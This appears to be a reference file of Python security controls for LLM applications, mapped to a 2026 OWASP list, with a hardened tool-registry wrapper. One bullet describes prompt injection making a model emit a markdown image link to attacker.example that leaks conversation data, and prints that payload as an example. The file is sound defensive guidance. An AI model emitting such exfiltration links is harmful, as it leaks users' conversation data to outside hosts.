# OWASP Top 10 for LLM Applications (2026 Final) — Python Controls

> Note: OWASP Top 10 for LLM Applications **2026** (Final, published August 2026) supersedes the archived 2025 edition. See [`SKILL.md`](../SKILL.md) for the full 10-row summary table; below are concrete Python implementation notes for the highest-risk controls (**LLM03:2026** Excessive Agency, **LLM04:2026** Supply Chain, **LLM06:2026** Unbounded Consumption, **LLM08:2026** Hidden Context Exposure, and **LLM10:2026** Improper Output Handling).

## High-Impact Python Web-App Controls

- **Model & package supply chain (LLM04:2026):** Pin model snapshots/digests, load weights with **`safetensors`** (never untrusted `pickle` / `torch.load(..., weights_only=False)`), and verify third-party SDK/MCP packages via [`python-supply-chain-security`](../../../skills/08-security/python-supply-chain-security/SKILL.md).
- **Hidden Context Exposure (LLM08:2026):** Never place API keys, tenant policies, or authorization predicates inside system prompts or hidden context; enforce every access-control check in deterministic host code.
- **Async SSE streaming cancellation (LLM06:2026):** When streaming token completions over ASGI SSE (`StreamingResponse`), poll `await request.is_disconnected()` (or cancel the upstream SDK stream on client disconnect / `asyncio.CancelledError`) and enforce a hard wall-clock `asyncio.timeout(...)` so abandoned browser tabs do not keep burning upstream model tokens.
- **Sanitized tool errors back to the model (LLM02:2026 / LLM08:2026):** Catch internal exceptions (`SQLAlchemyError`, `DatabaseError`, tracebacks, connection strings) inside tool wrappers and return a generic structured error code to the LLM (`{"error": "lookup_failed"}`) while logging full diagnostics server-side with redaction.
- **Markdown-image exfiltration defense (LLM01:2026 / LLM10:2026):** Prompt-injected models can emit `![x](https://attacker.example/leak?d=...)` to exfiltrate conversation data when rendered in a web UI. Sanitize rendered HTML with **`nh3`** (stripping untrusted `<img>` tags or external image hosts) and pair it with a strict `Content-Security-Policy: img-src 'self' data:` header.

## Hardened Python Tool-Execution Wrapper

```python
from collections.abc import Callable
from pydantic import BaseModel, ConfigDict


class ToolPolicyError(PermissionError):
    pass


class ToolRegistry:
    def __init__(self) -> None:
        self._tools: dict[str, tuple[type[BaseModel], Callable[..., object], bool]] = {}

    def register(
        self,
        name: str,
        schema: type[BaseModel],
        handler: Callable[..., object],
        *,
        requires_approval: bool = False,
    ) -> None:
        if schema.model_config.get("extra") != "forbid":
            raise ValueError(f"Tool schema {schema.__name__} must set ConfigDict(extra='forbid')")
        self._tools[name] = (schema, handler, requires_approval)

    def invoke(
        self,
        name: str,
        raw_args: dict[str, object],
        *,
        authenticated_tenant_id: str,
        allowed_tools: frozenset[str],
        remaining_steps: int,
        human_approved: bool = False,
    ) -> object:
        if remaining_steps <= 0:
            raise ToolPolicyError("Agent loop exceeded maximum step budget")
        if name not in allowed_tools or name not in self._tools:
            raise ToolPolicyError(f"Tool not permitted: {name}")
        schema, handler, requires_approval = self._tools[name]
        if requires_approval and not human_approved:
            raise ToolPolicyError(f"Tool {name} requires explicit human approval")
        validated = schema.model_validate(raw_args)
        # Always pass host-authenticated tenant_id explicitly; never read tenant scope from raw_args.
        return handler(validated, tenant_id=authenticated_tenant_id)
```
